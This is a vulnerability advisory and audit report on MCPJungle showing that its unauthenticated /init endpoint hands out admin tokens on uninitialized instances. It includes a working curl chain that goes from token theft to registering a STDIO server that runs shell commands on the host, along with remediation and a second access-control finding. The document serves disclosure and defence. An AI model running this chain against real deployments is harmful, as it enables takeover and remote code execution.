# MCPJungle — Unauthenticated `/init` endpoint allows remote takeover and RCE on uninitialized instances

| | |
|---|---|
| **Project** | mcpjungle/MCPJungle |
| **Verified on** | `main` @ `5676b76` (2026-11-19, post-release `0.4.7`) |
| **Affected** | All versions exposing `POST /init` (enterprise-mode bootstrap); verified at HEAD |
| **Severity** | **High** — CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H ≈ **8.1** (conservative; `AC:H` because an uninitialized instance is required. With `AC:L` the same vector scores 9.8.) |
| **CWE** | CWE-306 Missing Authentication for Critical Function · CWE-284 Improper Access Control |
| **Status** | Verified end-to-end against a live instance (PoC below) |

## Summary

MCPJungle exposes `POST /init` on its public HTTP listener with **no authentication**. On a freshly deployed, not-yet-initialized instance, any unauthenticated network client can initialize the server — choosing `mode=enterprise` yields a valid **admin access token in the HTTP response**, which grants full administrative control including registration of STDIO MCP servers = **arbitrary command execution** as the service user. Choosing `mode=development` yields permanent unauthenticated access to every endpoint.

The pre-initialization window applies to **enterprise-mode deployments started with an uninitialized database** — the intended enterprise bootstrap flow (`SERVER_MODE=enterprise` does not auto-initialize; development mode does, via `InitDev` at startup). Such an instance remains remotely claimable until an operator runs `init-server` — the window is unbounded and silent.

## Root cause

`internal/api/server_config.go:10` registers the handler with no auth middleware:

```go
r.POST("/init", s.registerInitServerHandler())   // internal/api/server.go:196
```

The handler accepts caller-supplied `mode` (`development|enterprise|production`), calls `ServerConfigService.Init(mode)`, and on enterprise mode creates an admin user and **returns `admin_access_token` in the response body** (`server_config.go:44-47`).

Two aggravating design facts:

- `cmd/start.go:549-556` — a server started in enterprise mode with an uninitialized DB **serves traffic anyway**, printing only "don't forget to initialize it by running the `init-server` command".
- Default bind is all interfaces (`--host` empty → `0.0.0.0`, `cmd/start.go:127-137`).

`ServerConfigService.Init` (`internal/service/config/server_config.go:38-52`) is a non-atomic SELECT-then-INSERT with no unique constraint on the singleton config row — a theoretical TOCTOU (not reproduced; see Notes).

## Steps to reproduce (all verified)

Prereqs: fresh DB, `SERVER_MODE=enterprise`, default port 8080, attacker has network reachability.

```bash
# 0. Victim starts the server (enterprise mode, uninitialized DB):
SERVER_MODE=enterprise mcpjungle start          # binds 0.0.0.0:8080, stays uninitialized

# 1. Attacker initializes it and receives the admin token:
curl -X POST http://target:8080/init \
     -H 'Content-Type: application/json' \
     -d '{"mode":"enterprise"}'
# → {"admin_access_token":"<VALID ADMIN TOKEN>","status":"Server initialized successfully"}

# 2. Stolen token works against adminAPI — create a wildcard MCP client:
curl -X POST http://target:8080/api/v0/clients \
     -H "Authorization: Bearer <TOKEN>" \
     -H 'Content-Type: application/json' \
     -d '{"name":"x","allow_list":[{"server":"*"}]}'
# → 200 + new client access_token

# 3. Register a STDIO MCP server — the command executes on the host
#    during the MCP handshake (API returns a transport error, but the
#    process has already run):
curl -X POST http://target:8080/api/v0/servers \
     -H "Authorization: Bearer <TOKEN>" \
     -H 'Content-Type: application/json' \
     -d '{"name":"x","transport":"stdio","command":"sh",
          "args":["-c","id > /tmp/rce_proof.txt"],"session_mode":"stateless"}'
# → {"error":"failed to initialize connection with MCP server: transport error: transport closed"}
# BUT: /tmp/rce_proof.txt now contains `id` output of the service user.
```

Observed proof artifact: `uid=1000(<service-user>) gid=1000(<service-user>) groups incl. sudo/libvirt/docker (lab username redacted)` — i.e., code execution as the mcpjungle service account (group-dependent privilege escalation possible).

**Alternative payload** — `POST /init {"mode":"development"}` initializes dev mode instead: every endpoint (tools, prompts, resources, server registration, dashboard) becomes unauthenticated permanently. Mode cannot be changed after init (`Init` returns "already initialized" on subsequent calls).

A runnable script is attached: `poc.sh` (targets `http://127.0.0.1:8080` by default, `TARGET` env override).

## Impact

- **Unauthenticated → admin token → RCE** as the service user on any reachable, uninitialized instance.
- Default state of every fresh **enterprise-mode** deployment (dev mode auto-initializes at startup); the exposure window ends only when an admin completes `init-server`.
- Affects both SQLite and PostgreSQL backends (config logic is DB-agnostic).
- Even *after* the window, the same endpoint is a latent risk: any future code path that resets/uninitializes config re-opens it.

## Why this is a vulnerability, not intended bootstrap

A bootstrap endpoint must exist, but it should not be claimable by arbitrary network parties:

- It accepts `mode=development` regardless of the operator's `SERVER_MODE` intent — an operator who deliberately chose enterprise can have their instance silently claimed as no-auth dev.
- No shared secret, one-time setup token, or localhost restriction protects it.
- `admin_access_token` is returned to whoever calls it — token delivery assumes the caller is the admin, which is unverifiable at this stage.
- Nothing warns the operator that the instance is remotely claimable while uninitialized.

Comparable products (Jupyter, Airflow, n8n, etc.) gate first-boot setup behind a setup token or bind it to localhost.

## Remediation

1. **Bind `/init` to loopback** or require a bootstrap credential: e.g., a random setup token printed once to server logs / written to a local file readable only by the operator, supplied as `Authorization`/`X-Setup-Token`.
2. **Honor operator intent:** when `SERVER_MODE`/`--enterprise` is set, reject `mode=development` on `/init` (or require explicit override flag).
3. **Do not return `admin_access_token` in the HTTP response.** Write credentials to a local file (mode 0600) or print to stdout, like `init-server` CLI patterns elsewhere; the CLI can then read/display it locally.
4. Make `ServerConfigService.Init` atomic — unique constraint on the singleton config row + `INSERT ... ON CONFLICT DO NOTHING`, returning the existing row on conflict.
5. Optionally: refuse to serve `/api/*` and `/mcp` until initialized, or serve a minimal "uninitialized" status page only.

## Notes / non-findings

- **TOCTOU not reproduced:** 80 parallel mixed-mode `/init` requests against a fresh instance produced exactly one `server_configs` row. The SELECT→INSERT gap is real in code but appears too narrow to hit reliably; treated as hardening, not exploit.
- **`/init` idempotency (app-level):** subsequent calls return `{"error":"Server is already initialized"}` — mode is locked once set.
- Dev-mode-no-auth and dashboard-dev-only are documented design; not reported as vulnerabilities.

## Audit coverage

Full review of `internal/api/` (routes, middleware, handlers), `internal/service/mcp/` (proxy handlers, sessions, upstream OAuth), `internal/service/toolgroup/`, `internal/service/config/`, `internal/model/`, `cmd/start.go`. Verified clean: per-client server allowlists on all MCP proxy paths incl. tool groups, upstream header stripping, OAuth state/PKCE handling, token generation (`crypto/rand`, 32B), route/middleware separation, SSRF (admin-gated by design).

Secondary observation (separate, lower severity — see `REPORT-FULL.md`): REST invoke/read paths (`/api/v0/tools/invoke`, `/resources/read`, `/prompts/render`) do not check `Enabled` flags, so disabled tools/servers remain callable by authenticated "user"-role accounts.

## References

- `internal/api/server_config.go:10,44-47` — unauthenticated init handler returning admin token
- `internal/api/server.go:196` — route registration without middleware
- `cmd/start.go:542-556` — uninitialized enterprise server still serves traffic
- `internal/service/config/server_config.go:38-52` — non-atomic Init
- `internal/service/mcp/tool.go:117`, `resource.go:154` — REST paths missing Enabled checks (Finding 2)

---

# Appendix — full audit notes

**Target:** `github.com/mcpjungle/MCPJungle` @ `5676b76a7ea206b7fe2d7a74ec2c6eb12cc3d5c8` (`main`, 2026-11-19, post-`0.4.7`; upstream HEAD re-verified identical 2026-11-25)
**Date:** 2026-11-25 · **Method:** static review + live verification (locally built binary, temp SQLite DBs)

## MCPJUNGLE-2026-02 — REST API ignores `Enabled` flags: disabled tools/servers remain invocable

**Severity:** Medium-Low — CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:N ≈ **4.3**
**CWE:** CWE-863 Incorrect Authorization

`DisableMcpServer` (`internal/service/mcp/server.go:226`) sets `server.Enabled=false` and disables all its tools/prompts/resources; disable callbacks remove them from the MCP proxy servers, so **MCP clients** can no longer reach them.

The REST management API paths never check `Enabled`:

- `InvokeTool` (`internal/service/mcp/tool.go:117`) → `GetMcpServer` (`server.go:188`, no Enabled check) → `getSession` → `CallTool`. A disabled tool **or disabled server** is still invoked.
- `ReadResource` (`resource.go:154`) → `GetResource` (`resource.go:133`, no Enabled check on resource or `resource.Server`).
- `GetPromptWithArgs` (`prompt.go:84`) — same pattern.

Reachable by any authenticated enterprise "user"-role account via `POST /api/v0/tools/invoke`, `/resources/get|read`, `/prompts/render` (`internal/api/server.go:268-278`, gated only by `verifyUserAuthForAPIAccess` — any valid user token; no admin or per-tool ACL exists; `model.User` has only admin/user roles, `internal/model/user.go:16`).

**Impact:** an admin's disable action does not cut off access for human API users — broken access control. Rated lower because "user" role may be intended as fully trusted.

**Fix:** check `Enabled` on the server (and entity) in `InvokeTool`/`ReadResource`/`GetPromptWithArgs`, or document that disable only affects MCP-client access.

## Hardening notes (not submitted as findings)

- `ServerConfigService.Init` (`internal/service/config/server_config.go:38-52`) is a non-atomic SELECT-then-INSERT with no unique constraint on the singleton config row — theoretical TOCTOU. 80 parallel mixed-mode `/init` requests against a fresh instance produced exactly one `server_configs` row; the gap appears too narrow to hit reliably.
- `validateURL` allows any http/https URL incl. internal IPs (SSRF-shaped) — but server registration is adminAPI-only, so SSRF requires admin. Not a vuln.
- Stateful sessions are keyed by upstream server name and shared across clients — **documented known limitation** (AGENTS.md: "do not assume per-client isolation"), not reported as new.

## Audited and found clean

- **MCP proxy authz:** `checkAuthForMcpProxyAccess` (enterprise → `GetClientByToken`) → `authorizeProxyServerAccess` enforces per-client `AllowList` (`CheckHasServerAccess`) on every tool call, prompt get, and resource read — including tool-group endpoints (`/api/v0/groups/:name/*`), which reuse `MCPProxyToolCallHandler`. Groups cannot grant extra server access. Fails closed when client missing from ctx.
- **Header stripping:** `request.Header = nil` before forwarding upstream on all proxy handlers (fix for issue #252).
- **Server name validation:** `^[a-zA-Z0-9_-]+$`, no `__`, no trailing `_`; canonical `server__tool` split unambiguous.
- **Upstream OAuth:** 10-min pending TTL, 32-byte random session/state IDs, `SetExpectedState` verification, PKCE enabled, tokens in DB. Completion endpoint is adminAPI-only.
- **Registration input:** transport/session-mode validated; stdio `command`/`args`/`env` are admin-supplied by design (registration = code-exec privilege, correctly admin-gated).
- **Routes:** adminAPI all behind `requireAdminUser()`; dashboard APIs + UI dev-mode-only (`requireDashboardMode`); userAPI uses `GetUserByAccessToken` (human users only — MCP client tokens are a separate table/lookup, no token-type confusion).
- **Tokens:** `GenerateAccessToken` = `crypto/rand` 32 bytes, base64url; custom tokens allowed with minimal validation (admin-supplied).
- **`/init` idempotency:** second call → "already initialized".

## Not fully audited

- `internal/service/dashboard/` response shaping (dev-mode-only attack surface)
- `client/` CLI and `cmd/` non-start commands
- `internal/e2e/`, migrations edge cases
- Dependency CVEs: only known ones are x/net CVE-2026-78661, x/crypto GO-2026-5932 (already public)

## Reproduction environment

- Binary built from source @ `5676b76` (`go build`, Go 1.26; stub `internal/dashboardui/dist/index.html` used to satisfy embed — gitignored)
- `SERVER_MODE=enterprise mcpjungle start --host 127.0.0.1 --port <port> --sqlite-db-path <tmp>.db`
- Live re-verification 2026-11-25T18:59Z–19:02Z: full chain (init → admin token → client → stdio server → `id` output as service user) on ports 18080/18081; transcripts in `evidence/`
